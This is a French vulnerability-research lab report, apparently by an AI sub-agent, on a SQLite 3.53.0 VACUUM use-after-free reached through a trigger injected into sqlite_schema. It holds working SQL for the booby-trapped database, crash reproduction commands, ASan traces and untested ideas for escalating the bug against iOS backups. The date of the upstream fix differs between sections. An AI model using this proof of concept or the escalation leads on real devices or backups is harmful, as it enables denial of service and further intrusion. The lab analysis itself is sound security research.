# rtree-trigger — VACUUM corrupt-schema → CREATE TRIGGER → R-Tree UAF (SQLite 3.53.0 / fork Apple 3.54.0)

Sous-agent « rtree-trigger », 2026-12-23. Périmètre : `Nobreak/agents/rtree-trigger/` et
`/tmp/rtree-trigger/`. Aucun autre fichier du dépôt modifié, aucun commit/push, aucun appareil.

**Statut : laboratoire Linux x86_64, SQLite 3.53.0 (amalgame officiel, sha256
`c94657c2a08ed5f3f61a25f0018eb2f64ec42fd053da26d741db9e52e6ffaa77`), ASan + non-ASan. Rien n'a été
testé sur iPhone.** Faits mesurés, hypothèses et échecs sont séparés.

---

## 0. Résumé

1. **Crash reproduit** : la base piégée décrite par la recherche publique `Ping-2o/duper-cves`
   (`o1prep.db`, 20 480 o) provoque bien un **heap-use-after-free** sous ASan sur SQLite **3.53.0**
   (base du fork Apple d'avril 2026), à l'ouverture `READONLY` + `VACUUM main INTO`.
   - Objet libéré : le `Btree` de la base temporaire `vacuum_XXXX` (72 o demandés sur notre build
     x86_64, région ASan de 80 o avec l'en-tête de 8 o du build ASan), libéré par
     `sqlite3BtreeClose(pDb->pBt)` dans `sqlite3RunVacuum` (fin de VACUUM), puis relu par
     `sqlite3BtreeEnter` ← `sqlite3BtreeCloseCursor` ← `sqlite3VdbeFreeCursorNN` ←
     `closeAllCursors` ← `sqlite3VdbeHalt` ← `sqlite3_finalize` ← `sqlite3_blob_close` ←
     `nodeBlobReset` ← `rtreeEndTransaction`/`rtreeRollback` ← `sqlite3VtabRollback` ←
     `sqlite3RollbackAll` ← `sqlite3VdbeHalt` ← `sqlite3VdbeExec` (OP_Vacuum).
   - Même résultat avec `SQLITE_THREADSAFE=0` et `SQLITE_THREADSAFE=1`. En non-ASan (glibc), le
     `VACUUM` renvoie `rc=1` (`no such table: main.r_rowid`) **sans crash** : le comportement dépend
     de l'allocateur (sur macOS/iOS, le bloc libéré est écrasé → crash `0x28` rapporté par duper).
2. **Mécanisme confirmé** : `sqlite3RunVacuum` recopie le schéma de `main` dans `vacuum_db` avec
   `execSql`, qui n'accepte que les textes `sql` commençant par `CRE` ou `INS` (3 octets ; ancien
   code). Une ligne `sqlite_schema` `type='index'` dont le `sql` est
   `CREATE TRIGGER tr AFTER INSERT ON t BEGIN INSERT INTO r VALUES(1,0,1); END` est donc exécutée
   dans `vacuum_db` ; une ligne `type='table'`, `name='r'`, `rootpage=2`, `sql='CREATE VIRTUAL
   TABLE r USING rtree(id,x0,x1)'` (lignes `r_*` supprimées du schéma) fait créer le vtab R-Tree
   dans `vacuum_db` (`rtreeInit isCreate=1 argv1=vacuum_…` observé). Pendant la copie
   `INSERT INTO vacuum_db.t SELECT * FROM main.t`, le trigger s'exécute, tente `INSERT INTO r`,
   échoue (`no such table: main.r_rowid`), le blob R-Tree reste ouvert, puis le rollback déclenche
   l'UAF sur le `Btree` déjà libéré.
3. **Exploitabilité : NON démontrée — oracle de crash (DoS) uniquement en l'état.** La trace
   d'allocations SQLite montre qu'entre la libération du `Btree` (et du `BtShared`) et l'UAF, il
   n'y a **aucune allocation** (uniquement des `free` venant de
   `sqlite3ResetAllSchemasOfConnection`) : impossible de récupérer le bloc libéré avec des données
   attaquant dans ce chemin. Sur iOS (XZone), les métadonnées de free-list (cookie + lien PAC)
   écrasent le début du bloc libéré, ce qui explique le crash à `0x28` rapporté par duper (lecture
   d'un champ via un pointeur écrasé) ; pas de contrôle de flot.
4. **Découverte collatérale (même levier, réutilisable ailleurs)** : un trigger injecté par
   `type='index'` s'exécute pendant le VACUUM et permet de la **DML arbitraire dans `vacuum_db`**
   (INSERT / UPDATE / DELETE sur les tables en cours de copie), y compris **l'écriture dans
   `vacuum_db.sqlite_schema`** (UPDATE / INSERT de lignes). La base de sortie contient alors le
   schéma modifié par l'attaquant (preuves T1–T5, T8 ci-dessous). Limites : pas de DDL ni
   d'ATTACH dans un trigger ; `main` reste en lecture seule ; le schéma injecté n'est pas
   ré-exécuté dans le même VACUUM.
5. **Différence de version** : l'amalgame upstream **3.54.0** (oct. 2026) rejette le schéma piégé
   (`malformed database schema (tr)`) et ne crashe pas (`rc=1`). Le fork Apple (source id avril
   2026) est plus ancien ; duper a vérifié dans le binaire Apple 27.3 l'ancien contrôle
   `CRE`/`INS` et l'absence de `sqlite3VtabRollback` (non re-vérifié ici sur le binaire arm64e).

---

## 1. Environnement et reproduction

- Amalgame SQLite **3.53.0** : `https://www.sqlite.org/2026/sqlite-amalgamation-3530000.zip`
  (sha256 de `sqlite3.c` : `c94657c2a08ed5f3f61a25f0018eb2f64ec42fd053da26d741db9e52e6ffaa77`).
- Compilation (comme `lab/sqlite/run_tests.sh`, `SQLITE_THREADSAFE=0` ou `1`) avec FTS3/4/5,
  FTS3_TOKENIZER, RTREE, DBSTAT, etc. :
  - `/tmp/rtree-trigger/sqlite3_asan` (THREADSAFE=0, `-fsanitize=address`)
  - `/tmp/rtree-trigger/sqlite3_ts_asan` (THREADSAFE=1, `-fsanitize=address`)
  - `/tmp/rtree-trigger/sqlite3_ts` (THREADSAFE=1, sans ASan)
  - `/tmp/rtree-trigger/harness_dbg` : harnais `sqlite3_open_v2(READONLY)` +
    `PRAGMA page_count` / `freelist_count` + `VACUUM main INTO`, avec allocateur SQLite
    instrumenté (`sqlite3_config(SQLITE_CONFIG_MALLOC)`) et `fprintf` sur les étapes clés.
- Base `poc/o1.db` : 20 480 o, sha256
  `76b724966d6e93e7a35df3707cc72a0828657898ffc8d2fb7f0869c77e6b7735` (générée par
  `poc/mk_o1.sh` ; la base `o1prep.db` de duper, sha256 `770c5c3a…`, est le même contenu logique
  produit par un autre build). **Ne pas lancer VACUUM sur ce fichier** : le piège serait perdu.

```sh
SQLITE353=/tmp/rtree-trigger/sqlite3_353 bash poc/mk_o1.sh o1.db   # construit o1.db
# Crash ASan (attendu : rc=1 + heap-use-after-free) :
ASAN_OPTIONS=detect_leaks=0 /tmp/rtree-trigger/sqlite3_ts_asan \
  "file:o1.db?mode=ro" "VACUUM main INTO 'out.db';"
# Non-ASan (glibc) : rc=1, pas de crash :
/tmp/rtree-trigger/sqlite3_ts "file:o1.db?mode=ro" "VACUUM main INTO 'out.db';"
```

SQL de construction (rappel) :

```sql
.dbconfig defensive off
PRAGMA writable_schema=ON;
CREATE TABLE t(a);
INSERT INTO t VALUES(1);
CREATE VIRTUAL TABLE r USING rtree(id, x0, x1);
UPDATE sqlite_schema SET rootpage=2 WHERE name='r';
DELETE FROM sqlite_schema WHERE name GLOB 'r_*';
INSERT INTO sqlite_schema VALUES('index', 'tr', 't', 0,
  'CREATE TRIGGER tr AFTER INSERT ON t BEGIN INSERT INTO r VALUES(1,0,1); END');
PRAGMA writable_schema=RESET;
```

---

## 2. Trace ASan (THREADSAFE=1) — `logs/asan_o1_threadsafe.txt`

```text
ERROR: AddressSanitizer: heap-use-after-free on address 0x507000000819
READ of size 1 at 0x507000000819 thread T0
    #0 sqlite3BtreeEnter            sqlite3.c:72874   (if( !p->sharable ) return;)
    #1 sqlite3BtreeCloseCursor      sqlite3.c:77923
    #2 sqlite3VdbeFreeCursorNN      sqlite3.c:90471
    #3 closeCursorsInFrame          sqlite3.c:90495
    #4 closeAllCursors              sqlite3.c:90541
    #5 sqlite3VdbeHalt              sqlite3.c:91033
    #6 sqlite3VdbeReset             sqlite3.c:91292
    #7 sqlite3_finalize             sqlite3.c:93614
    #8 sqlite3_blob_close           sqlite3.c:106176
    #9 nodeBlobReset                sqlite3.c:218776
    #10 rtreeEndTransaction         sqlite3.c:221327
    #11 rtreeRollback               sqlite3.c:221331
    #12 callFinaliser               sqlite3.c:162575
    #13 sqlite3VtabRollback         sqlite3.c:162615
    #14 sqlite3RollbackAll          sqlite3.c:188584
    #15 sqlite3VdbeHalt             sqlite3.c:91134
    #16 sqlite3VdbeExec             sqlite3.c:105733
0x507000000819 is located 25 bytes inside of 80-byte region [0x507000000800,0x507000000850)
freed by thread T0 here:
    #3 sqlite3BtreeClose           sqlite3.c:76065   (sqlite3_free(p))
    #4 sqlite3RunVacuum             sqlite3.c:161579
previously allocated by thread T0 here:
    #5 sqlite3BtreeOpen            sqlite3.c:75667
```

- Le build ASan ajoute un en-tête SQLite de 8 o (`sqlite3MemMalloc` sans `SQLITE_MALLOCSIZE`) :
  la région de 80 o = `sizeof(Btree)` 72 + 8. L'octet lu à `+25` de la région est `p->sharable`
  (offset 17 du `Btree`). Sur le binaire Apple (`sqlite3MemMalloc` sans en-tête, voir
  `agents/ios-sqlite`), le bloc demandé est 72 o (bac XZone 80, cf. `agents/allocator-273`).
- `THREADSAFE=0` (`logs/asan_o1_single.txt`) : `sqlite3BtreeEnter` est `p->pBt->db = p->db` ;
  ASan rapporte `READ of size 8` à `+16` de la région (soit `p->pBt`, offset 8 du `Btree`), même
  pile, même objet libéré par `sqlite3BtreeClose` ← `sqlite3RunVacuum`.
- `page_count` sur `o1.db` renvoie déjà `rc=11` (`malformed database schema (tr)`) ; le VACUUM
  poursuit malgré tout (le schéma est rechargé par `execSql`).
- Le déclenchement a été tracé par `tools/patch_dbg.py` (marqueurs `@@`) : `rtreeInit isCreate=1
  argv1=vacuum_60db9c6b5e7bd0b0 argv2=r`, puis `end_of_vacuum rc=1 pBt=…99080`,
  `closing vacuum btree`, `BtreeCloseCursor pCur=…79330 pBtree=…99080 (LIBÉRÉ) pBt=…99170
  (LIBÉRÉ)` dans `RollbackAll enter tripCode=0 nVTrans=1`.

---

## 3. Analyse du UAF et de l'exploitabilité

### 3.1 Ce qui se passe dans `sqlite3RunVacuum` (3.53.0)

1. `ATTACH` de `vacuum_XXXX` (`sqlite3BtreeOpen` alloue `Btree` 72 o puis `BtShared` 152 o).
2. Miroir du schéma (`db->init.iDb = nDb`) :
   - `execSqlF("SELECT sql FROM main.sqlite_schema WHERE type='table' AND … rootpage>0")` :
     exécute `CREATE VIRTUAL TABLE r USING rtree(…)` dans `vacuum_db` (le `rootpage=2` forcé
     contourne `coalesce(rootpage,1)>0`).
   - `execSqlF("SELECT sql FROM main.sqlite_schema WHERE type='index'")` : exécute le
     `CREATE TRIGGER tr …` (commence par `CRE`) → trigger créé dans `vacuum_db`.
3. Copie : `INSERT INTO vacuum_db."t" SELECT * FROM main."t"` → le trigger `AFTER INSERT` tire,
   fait `INSERT INTO r …` → R-Tree ouvre un blob incrémental (`pNodeBlob`) puis échoue
   (`no such table: main.r_rowid`) → erreur → `goto end_of_vacuum`.
4. `end_of_vacuum` : `sqlite3BtreeClose(pDb->pBt)` **libère `BtShared` puis `Btree`** ;
   `sqlite3ResetAllSchemasOfConnection(db)` ; retour `rc=1` à l'opcode `OP_Vacuum`.
5. `sqlite3VdbeHalt` → `sqlite3RollbackAll` → `sqlite3VtabRollback` → `callFinaliser` →
   `rtreeRollback` → `rtreeEndTransaction` → `nodeBlobReset` → `sqlite3_blob_close` →
   `sqlite3_finalize` → `sqlite3VdbeHalt` → `closeAllCursors` → `sqlite3BtreeCloseCursor(pCur)`
   avec `pCur->pBtree` = `Btree` de `vacuum_db` **déjà libéré**.
6. Le correctif upstream du 18/19/12/2026 ajoute `sqlite3VtabRollback(db)` avant
   `sqlite3BtreeClose(pDb->pBt)` ; le fork Apple ne l'a pas (duper §1.4 ; non re-désassemblé ici).

### 3.2 Fenêtre d'allocation (trace `logs/alloc_window.txt`)

- `A 274 72 0x…cea270` = `Btree` ; `A 275 152 0x…cea360` = `BtShared`.
- `F 1439 0x…cea360` (BtShared), `F 1440 0x…cea270` (Btree) ; puis **uniquement des `F`**
  (libérations par `sqlite3ResetAllSchemasOfConnection`) jusqu'au retour du VACUUM
  (`@@ AFTER VACUUM 1548`). Aucune allocation `A`/`R` entre la libération et l'UAF
  (le rollback/UAF a lieu avant `AFTER VACUUM`, pendant `sqlite3_exec`).
- Conséquence : le bloc libéré n'est **pas** récupéré par une donnée attaquant avant d'être relu.
  L'UAF lit le contenu laissé par le free (glibc : tcache ; XZone iOS : cookie + lien PAC dans
  les premiers octets, puis champs résiduels).
- Sur iOS (`agents/allocator-273/RAPPORT.md`) : `BackupAgent2` utilise XZone ; `Btree` 72 o →
  bac 80 o, `BtShared` 152 o → bac 160 o. Le free XZone écrit les métadonnées de free-list
  (cookie + lien signé PAC) au début du bloc, ce qui rend le pointeur `pBt`/`pPager` non
  contrôlable ; le crash `0x28` observé par duper sur iOS 27.0 RC (et le SIGSEGV macOS)
  correspond à une lecture via ce champ écrasé/à zéro. **Pas de chemin vers un contrôle de flot
  ou une lecture/écriture arbitraire démontré.**

### 3.3 Ce qu'il faudrait pour exploiter (hypothèses, non démontrées)

- Réutiliser le bloc `Btree` (72 o / bac 80) ou `BtShared` (152 o / bac 160) **entre** le free et
  la relecture par `sqlite3BtreeEnter`/`sqlite3BtreeCloseCursor` avec un contenu attaquant.
  Pistes examinées :
  - une allocation dans `sqlite3ResetAllSchemasOfConnection` : aucune observée ;
  - un autre vtab dans `aVTrans` dont `xRollback` allouerait avant `rtreeRollback` : seuls
    FTS3/FTS4 (`fts3RollbackMethod` → `sqlite3Fts3PendingTermsClear`, libère) et R-Tree ont un
    `xRollback` non nul ; FTS5 et les autres modules n'en ont pas. Non concluant ;
  - une allocation après le retour du VACUUM, dans la même instruction : le chemin de sauvegarde
    local exécute `VACUUM "main" INTO '%q'` seul (`_sqlite3_db_copy_compact`) ; pas d'autre
    instruction attaquant dans la même session. Non démontré.
- Contrôler les champs du `Btree`/`BtShared` avant le free (p. ex. `sharable`, `locked`,
  `pNext`/`pPrev`) pour détourner `sqlite3BtreeEnter` : ces champs sont pilotés par SQLite, pas
  par le SQL ; `sharable` vaut 0 hors shared-cache (non activé par `backupd`).
- Conclusion : **le UAF R-Tree est un oracle de crash fiable (déni de service de la sauvegarde,
  pas de panique d'après duper), pas un primitif d'exécution de code en l'état.**

---

## 4. Levier DML / `sqlite_schema` via trigger (découverte réutilisable)

Tant que `db->init.iDb = nDb` pendant le miroir du schéma, `CREATE TRIGGER tr AFTER INSERT ON t
BEGIN … END` est créé dans `vacuum_db`. Le trigger tire pendant la copie et son corps peut faire
de la DML sur les tables de `vacuum_db`. Tests reproductibles (`poc/dml_demo.sh`,
`logs/dml_demo.txt`, base `poc/mkdb.py` : `t(a)=1`, `x(b)=0`) :

| Test | Corps du trigger `AFTER INSERT ON t` | Résultat du VACUUM | Base de sortie |
| --- | --- | --- | --- |
| T1 | `INSERT INTO x VALUES(1); UPDATE x SET b=99; DELETE FROM x WHERE b=1;` | `rc=0` | `t=1` ; `x=99` et `x=0` ; trigger `tr` présent dans `sqlite_schema` (`type='trigger'`) |
| T2 | `UPDATE t SET a=99;` | `rc=0` | `t=99` (la ligne copiée est modifiée) |
| T3 | `DELETE FROM t;` | `rc=0` | `t` vide (la ligne copiée est supprimée) |
| T4 | `UPDATE sqlite_schema SET sql='CREATE TABLE x(b,c)' WHERE name='x';` | `rc=0` | `sqlite_schema.sql` de `x` = `CREATE TABLE x(b,c)` dans la base de sortie ; trigger présent |
| T5 | `INSERT INTO sqlite_schema VALUES('table','y','y',0,'CREATE TABLE y(z)');` | `rc=0` | ligne `table|y|CREATE TABLE y(z)` ajoutée au schéma de sortie ; `SELECT * FROM y` → `malformed` (rootpage=0, attendu) |
| T7 | `UPDATE main.sqlite_schema SET sql='CREATE TABLE t(a,b)' WHERE name='t';` | `rc=1` | échec (source READONLY / schéma), sortie vide |
| T8 | (T1) | — | `trigger|tr|t|CREATE TRIGGER tr …` dans la base de sortie (le trigger survit à la sauvegarde) |

- **Ce que ça donne** : contrôle total des lignes copiées et de lignes arbitraires de
  `vacuum_db.sqlite_schema` dans le fichier de sortie ; DML (INSERT/UPDATE/DELETE) disponible
  pendant le VACUUM, donc au-delà du chemin « SELECT seul » (`CREATE TABLE … AS SELECT`).
- **Ce que ça ne donne pas** : DDL/ATTACH interdits dans un trigger ; `main` reste en lecture
  seule ; le schéma injecté n'est pas relu/ré-exécuté pendant le même VACUUM ; la base de sortie
  n'est pas rouverte par `BackupAgent2` (elle part dans la sauvegarde). Exploitable seulement
  comme brique : p. ex. combiner la DML avec d'autres bugs SQLite qui exigent `UPDATE`/`DELETE`
  (R-Tree UAF « Issue 7 » si un vtab R-Tree valide existait dans `vacuum_db`, `fts5DoSecureDelete`
  si `secure_delete`, etc.) ou préparer une base de sortie au schéma piégé pour un autre
  consommateur (restauration/unarchive — non testé ici).

---

## 5. Variantes et échecs

| Variante | Résultat |
| --- | --- |
| `type='table'` + `rootpage=0` + `sql='CREATE TRIGGER …'` | `VACUUM` `rc=0` ; le trigger est créé dans `vacuum_db`, puis la ligne `type='table'` est recopiée telle quelle à l'étape 4 → doublon de schéma ; la base de sortie ne se rouvre pas (`malformed database schema (tr)`). |
| R-Tree avec ses tables `r_*` conservées dans le schéma `main` | Échec `table "r_rowid" already exists` pendant le miroir (le `xCreate` R-Tree recrée les tables dans `vacuum_db`) ; pas d'UAF. |
| R-Tree avec `r_*` réordonnées avant `r` | Même échec `table "r_rowid" already exists`. |
| FTS5 avec `rootpage=1` et lignes `ft_*` supprimées + trigger `INSERT INTO ft` | Échec précoce (`database disk image is malformed`), pas d'UAF. |
| Upstream SQLite 3.54.0 (CLI, `mode=ro` + `VACUUM main INTO`) | `rc=1`, pas de crash ; ouverture : `malformed database schema (tr)`. |
| Non-ASan glibc (3.53.0, THREADSAFE=1) | `rc=1`, pas de crash (`no such table: main.r_rowid`) ; le UAF n'est visible que via ASan / allocateur qui écrase le bloc libéré. |

---

## 6. Applicabilité iOS 27.3 (24C69) et suites

- **Faits côté Apple (rapportés par duper-cves, non re-vérifiés ici)** : `libsqlite3.dylib` 27.3
  est le fork Apple 3.54.0, source id `2026-04-09 …8fa8248e…aapl` (base 3.53.0) ; le contrôle
  `execSql` 3 octets `CRE`/`INS` et l'absence de `sqlite3VtabRollback` ont été relevés dans le
  binaire ; un crash identique (`0x28`, `rtreeRollback → … → sqlite3VdbeFreeCursorNN`) a été
  obtenu sur appareil (iOS 27.0 RC, iPhone 16e) dans un test in-app ; le crash de `BackupAgent2`
  pendant une sauvegarde locale restait « PENDING » chez eux.
- **Test appareil possible (non fait)** : placer `o1.db` dans `Documents/` de hotd0g (ou une
  autre app) puis sauvegarde locale → attendu : `BackupAgent2` plante (SIGSEGV), la sauvegarde
  échoue, l'iPhone reste debout. Intérêt : confirmer la joignabilité du UAF dans le vrai
  `BackupAgent2` (27.3). À faire seulement avec l'accord du propriétaire ; ce n'est pas un
  primitif d'exploitation.
- **Pistes pour transformer le UAF** (non démontrées) : trouver un chemin où une allocation
  attaquant (contenu contrôlé, taille 72–80 o ou 152–160 o) a lieu entre le free du `Btree` et
  `sqlite3BtreeCloseCursor` (autre vtab avec `xCommit`/`xSync` allouant avant `rtreeRollback` sur
  un VACUUM réussi ; erreur/message ; etc.) ; ou un bug plus fort dans les correctifs absents du
  fork avril 2026 (piste `apple-353` : btree corrupt-page, autoindex, WAL/journal, etc.).
- Le levier DML/`sqlite_schema` (§4) est indépendant et déjà acquis au labo.

---

## 7. Fichiers livrés (tous dans `agents/rtree-trigger/`)

```text
RAPPORT.md
poc/mk_o1.sh            construction de o1.db (3.53.0, sans VACUUM)
poc/o1.db               base piégée (20 480 o, sha256 76b72496…)
poc/mkdb.py             générateur de bases pour les tests DML/trigger
poc/dml_demo.sh         T1–T5, T7, T8 (DML + sqlite_schema)
poc/run_asan.sh         rejoue le crash ASan (sqlite3_ts_asan)
poc/dml1_out.db         sortie T1 (x=99, 0 ; trigger conservé)
poc/a4_out.db           sortie T4 (sql de x modifié par le trigger)
logs/asan_o1_threadsafe.txt   trace ASan complète (THREADSAFE=1)
logs/asan_o1_single.txt       trace ASan complète (THREADSAFE=0)
logs/alloc_window.txt         extrait de la trace d'allocations autour du free et de l'UAF
logs/dml_demo.txt             sortie de dml_demo.sh
tools/harness.c         harnais READONLY + VACUUM INTO + allocateur journalisé
tools/patch_dbg.py      patch de trace @@ sur une copie de sqlite3.c 3.53.0
```

Références externes (recherche publique non revue par les pairs, à re-vérifier) :
`https://github.com/Ping-2o/duper-cves` (dossier `27_3_1_24C101_mobilebackup_145459/`,
notamment `92_mobilebackup_sqlite_bug.md` §1.3–§4 et `93_mobilebackup_device_run.md`) ;
amalgames `https://www.sqlite.org/2026/sqlite-amalgamation-3530000.zip` et
`sqlite-amalgamation-3540000.zip` ; correctif upstream `2e21a28e8d6f…` (16/12/2026) pour
CVE-2026-154740.
